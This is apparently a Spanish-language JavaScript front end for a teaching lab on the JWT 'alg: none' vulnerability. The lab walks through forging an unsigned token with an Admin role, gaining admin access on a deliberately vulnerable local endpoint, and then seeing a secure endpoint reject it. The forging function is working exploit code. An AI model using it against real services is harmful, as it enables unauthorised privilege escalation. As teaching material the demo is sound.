// Estado global de la aplicación
const state = {
    legitimateToken: null,
    maliciousToken: null,
    secureToken: null
};

// Función auxiliar para mostrar resultados
function showResult(elementId, message, type = 'success') {
    const element = document.getElementById(elementId);
    element.innerHTML = message;
    element.className = `result-box ${type}`;
    element.style.display = 'block';
}

// Función auxiliar para mostrar tokens
function showToken(elementId, token, title = 'Token Generado') {
    const element = document.getElementById(elementId);
    
    // Decodificar partes del token
    const parts = token.split('.');
    let headerDecoded = '';
    let payloadDecoded = '';
    
    try {
        if (parts[0]) {
            headerDecoded = atob(parts[0].replace(/-/g, '+').replace(/_/g, '/'));
        }
        if (parts[1]) {
            payloadDecoded = atob(parts[1].replace(/-/g, '+').replace(/_/g, '/'));
        }
    } catch (e) {
        console.error('Error decodificando token:', e);
    }
    
    element.innerHTML = `
        <h4>${title}</h4>
        <div class="token-value">
            <strong>Token completo:</strong><br>
            ${token}
        </div>
        ${headerDecoded ? `
        <div class="token-value">
            <strong>Header (decodificado):</strong><br>
            ${headerDecoded}
        </div>` : ''}
        ${payloadDecoded ? `
        <div class="token-value">
            <strong>Payload (decodificado):</strong><br>
            ${payloadDecoded}
        </div>` : ''}
    `;
    element.className = 'token-box show';
}

// Base64 URL encode/decode
function base64UrlEncode(str) {
    return btoa(str)
        .replace(/\+/g, '-')
        .replace(/\//g, '_')
        .replace(/=/g, '');
}

function base64UrlDecode(str) {
    str = str.replace(/-/g, '+').replace(/_/g, '/');
    while (str.length % 4) {
        str += '=';
    }
    return atob(str);
}

// FASE 1: Login Vulnerable
async function vulnerableLogin() {
    const username = document.getElementById('vulnUsername').value;
    const password = document.getElementById('vulnPassword').value;
    
    try {
        const response = await fetch('/api/vulnerableauth/login', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ username, password })
        });
        
        const data = await response.json();
        
        if (data.success) {
            state.legitimateToken = data.token;
            
            showResult('vulnLoginResult', 
                `✅ ${data.message}<br><br>
                <strong>Has obtenido un token JWT legítimo.</strong><br>
                El token está firmado con algoritmo HS256 y contiene role="${username === 'admin' ? 'Admin' : 'User'}".`,
                'success'
            );
            
            showToken('vulnTokenDisplay', data.token, '🔑 Token JWT Legítimo');
            
            // Habilitar botón de fase 2
            document.getElementById('btnAccessUser').disabled = false;
            
        } else {
            showResult('vulnLoginResult', `❌ ${data.message}`, 'error');
        }
    } catch (error) {
        showResult('vulnLoginResult', 
            `❌ Error de conexión: ${error.message}<br>
            Asegúrate de que el servidor esté corriendo en http://localhost:5000`,
            'error'
        );
    }
}

// FASE 2: Acceder como User (debe fallar)
async function accessVulnerableAdminAsUser() {
    if (!state.legitimateToken) {
        showResult('accessUserResult', '❌ Primero debes hacer login en la Fase 1', 'error');
        return;
    }
    
    try {
        const response = await fetch('/api/admin/vulnerable', {
            method: 'GET',
            headers: { 'Authorization': `Bearer ${state.legitimateToken}` }
        });
        
        if (response.status === 403) {
            showResult('accessUserResult', 
                `✅ <strong>Resultado esperado:</strong> Acceso denegado (403 Forbidden)<br><br>
                El servidor rechazó tu solicitud porque tu token tiene role="User", no "Admin".<br>
                <strong>Esto es correcto.</strong> Ahora pasemos a crear un token malicioso...`,
                'warning'
            );
            
            // Actualizar tabla de resumen
            document.getElementById('result1').innerHTML = '<span style="color: #f57c00;">❌ 403 Forbidden</span>';
        } else {
            const data = await response.json();
            showResult('accessUserResult', 
                `⚠️ Acceso concedido: ${JSON.stringify(data)}`,
                'warning'
            );
        }
    } catch (error) {
        showResult('accessUserResult', 
            `❌ Error: ${error.message}`,
            'error'
        );
    }
}

// FASE 3: Crear Token Malicioso
function createMaliciousToken() {
    const username = document.getElementById('maliciousUsername').value;
    const role = document.getElementById('maliciousRole').value;
    
    // Header con algoritmo "none"
    const header = {
        alg: "none",
        typ: "JWT"
    };
    
    // Payload con role elevado
    const payload = {
        nameid: "1",
        unique_name: username,
        role: role,
        jti: "123"
    };
    
    // Codificar header y payload
    const headerEncoded = base64UrlEncode(JSON.stringify(header));
    const payloadEncoded = base64UrlEncode(JSON.stringify(payload));
    
    // Token sin firma (termina con punto)
    const maliciousToken = `${headerEncoded}.${payloadEncoded}.`;
    
    state.maliciousToken = maliciousToken;
    
    showToken('maliciousTokenDisplay', maliciousToken, '⚠️ Token Malicioso Creado');
    
    document.getElementById('maliciousTokenInfo').innerHTML = `
        <h4>🔍 Análisis del Token Malicioso:</h4>
        <ul>
            <li><strong>Header:</strong> {"alg":"<span style="color: #f44336;">none</span>","typ":"JWT"}</li>
            <li><strong>Payload:</strong> {"unique_name":"${username}","role":"<span style="color: #f44336;">${role}</span>"}</li>
            <li><strong>Firma:</strong> <span style="color: #f44336;">VACÍA (sin firma)</span></li>
        </ul>
        <p><strong>⚠️ Este token NO tiene firma válida.</strong> Un servidor vulnerable lo aceptará sin verificar.</p>
    `;
    document.getElementById('maliciousTokenInfo').className = 'info-box-small show';
    
    // Habilitar botones de fase 4 y 5
    document.getElementById('btnExploit').disabled = false;
    document.getElementById('btnSecure').disabled = false;
}

// FASE 4: Explotar Vulnerabilidad
async function exploitVulnerability() {
    if (!state.maliciousToken) {
        showResult('exploitResult', '❌ Primero debes crear el token malicioso en la Fase 3', 'error');
        return;
    }
    
    try {
        const response = await fetch('/api/admin/vulnerable', {
            method: 'GET',
            headers: { 'Authorization': `Bearer ${state.maliciousToken}` }
        });
        
        const data = await response.json();
        
        if (response.ok) {
            showResult('exploitResult', 
                `<h3>🚨🚨🚨 ¡VULNERABILIDAD EXPLOTADA! 🚨🚨🚨</h3>
                <p style="font-size: 1.2em; margin: 15px 0;">
                    <strong>El servidor ACEPTÓ el token sin verificar la firma.</strong>
                </p>
                <div style="background: white; padding: 15px; border-radius: 5px; margin: 10px 0;">
                    <strong>Respuesta del servidor:</strong><br>
                    <pre style="background: #263238; color: #aed581; padding: 10px; border-radius: 3px; margin-top: 10px;">${JSON.stringify(data, null, 2)}</pre>
                </div>
                <p><strong>✅ Has conseguido acceso al panel de administración</strong> sin conocer la clave secreta, 
                simplemente cambiando el algoritmo a "none" y modificando el payload.</p>
                <p style="color: #b71c1c; font-weight: bold;">
                    Esto demuestra lo peligroso que es NO validar el algoritmo del JWT.
                </p>`,
                'exploit'
            );
            
            // Actualizar tabla
            document.getElementById('result2').innerHTML = '<span style="color: #f44336; font-weight: bold;">✅ 200 OK - VULNERABLE 🚨</span>';
        } else {
            showResult('exploitResult', 
                `❌ Ataque bloqueado: ${data.message}`,
                'error'
            );
        }
    } catch (error) {
        showResult('exploitResult', 
            `❌ Error: ${error.message}`,
            'error'
        );
    }
}

// FASE 5: Probar Endpoint Seguro
async function testSecureEndpoint() {
    if (!state.maliciousToken) {
        showResult('secureResult', '❌ Primero debes crear el token malicioso en la Fase 3', 'error');
        return;
    }
    
    try {
        const response = await fetch('/api/admin/secure', {
            method: 'GET',
            headers: { 'Authorization': `Bearer ${state.maliciousToken}` }
        });
        
        const data = await response.json();
        
        if (response.status === 401) {
            showResult('secureResult', 
                `<h3>✅ ¡ATAQUE BLOQUEADO CORRECTAMENTE!</h3>
                <p style="font-size: 1.1em; margin: 15px 0;">
                    <strong>El servidor seguro RECHAZÓ el token con algoritmo "none".</strong>
                </p>
                <div style="background: white; padding: 15px; border-radius: 5px; margin: 10px 0;">
                    <strong>Mensaje del servidor:</strong><br>
                    ${data.message}
                </div>
                <p><strong>Este es el comportamiento correcto.</strong></p>
                <p>El endpoint seguro:</p>
                <ul style="margin-left: 20px; margin-top: 10px;">
                    <li>✅ Verifica el algoritmo ANTES de procesar el token</li>
                    <li>✅ Solo acepta tokens con algoritmo HS256</li>
                    <li>✅ Requiere firma válida</li>
                    <li>✅ Valida la firma con la clave secreta</li>
                </ul>`,
                'success'
            );
            
            // Actualizar tabla
            document.getElementById('result3').innerHTML = '<span style="color: #4caf50; font-weight: bold;">❌ 401 Unauthorized - SEGURO ✅</span>';
        } else {
            showResult('secureResult', 
                `⚠️ El servidor aceptó el token: ${JSON.stringify(data)}`,
                'warning'
            );
        }
    } catch (error) {
        showResult('secureResult', 
            `❌ Error: ${error.message}`,
            'error'
        );
    }
}

// FASE 6: Login Seguro
async function secureLogin() {
    const username = document.getElementById('secureUsername').value;
    const password = document.getElementById('securePassword').value;
    
    try {
        const response = await fetch('/api/secureauth/login', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ username, password })
        });
        
        const data = await response.json();
        
        if (data.success) {
            state.secureToken = data.token;
            
            showResult('secureLoginResult', 
                `✅ ${data.message}<br><br>
                <strong>Token legítimo obtenido con credenciales de admin.</strong><br>
                Este token está firmado correctamente con HS256.`,
                'success'
            );
            
            showToken('secureTokenDisplay', data.token, '🔑 Token Admin Legítimo');
            
            // Habilitar botón
            document.getElementById('btnLegitAccess').disabled = false;
            
        } else {
            showResult('secureLoginResult', `❌ ${data.message}`, 'error');
        }
    } catch (error) {
        showResult('secureLoginResult', 
            `❌ Error: ${error.message}`,
            'error'
        );
    }
}

// Acceso legítimo con token de admin
async function accessSecureAdminLegit() {
    if (!state.secureToken) {
        showResult('legitAccessResult', '❌ Primero debes hacer login en esta fase', 'error');
        return;
    }
    
    try {
        const response = await fetch('/api/admin/secure', {
            method: 'GET',
            headers: { 'Authorization': `Bearer ${state.secureToken}` }
        });
        
        const data = await response.json();
        
        if (response.ok) {
            showResult('legitAccessResult', 
                `<h3>✅ Acceso Concedido con Token Legítimo</h3>
                <div style="background: white; padding: 15px; border-radius: 5px; margin: 10px 0;">
                    <strong>Respuesta del servidor:</strong><br>
                    <pre style="background: #263238; color: #aed581; padding: 10px; border-radius: 3px; margin-top: 10px;">${JSON.stringify(data, null, 2)}</pre>
                </div>
                <p><strong>Este es el flujo correcto:</strong></p>
                <ul style="margin-left: 20px; margin-top: 10px;">
                    <li>✅ Login con credenciales válidas de admin</li>
                    <li>✅ Token firmado correctamente con HS256</li>
                    <li>✅ Firma verificada por el servidor</li>
                    <li>✅ Acceso concedido legítimamente</li>
                </ul>`,
                'success'
            );
            
            // Actualizar tabla
            document.getElementById('result4').innerHTML = '<span style="color: #4caf50; font-weight: bold;">✅ 200 OK - LEGÍTIMO ✅</span>';
        } else {
            showResult('legitAccessResult', 
                `❌ Acceso denegado: ${data.message}`,
                'error'
            );
        }
    } catch (error) {
        showResult('legitAccessResult', 
            `❌ Error: ${error.message}`,
            'error'
        );
    }
}

// Scroll suave al hacer click en botones
document.querySelectorAll('button').forEach(button => {
    button.addEventListener('click', function() {
        setTimeout(() => {
            const resultBoxes = this.parentElement.querySelectorAll('.result-box, .token-box, .info-box-small');
            resultBoxes.forEach(box => {
                if (box.style.display === 'block' || box.classList.contains('show')) {
                    box.scrollIntoView({ behavior: 'smooth', block: 'nearest' });
                }
            });
        }, 100);
    });
});

console.log('🔐 JWT Security Demo cargado correctamente');
console.log('Para más información, visita: /README.md');
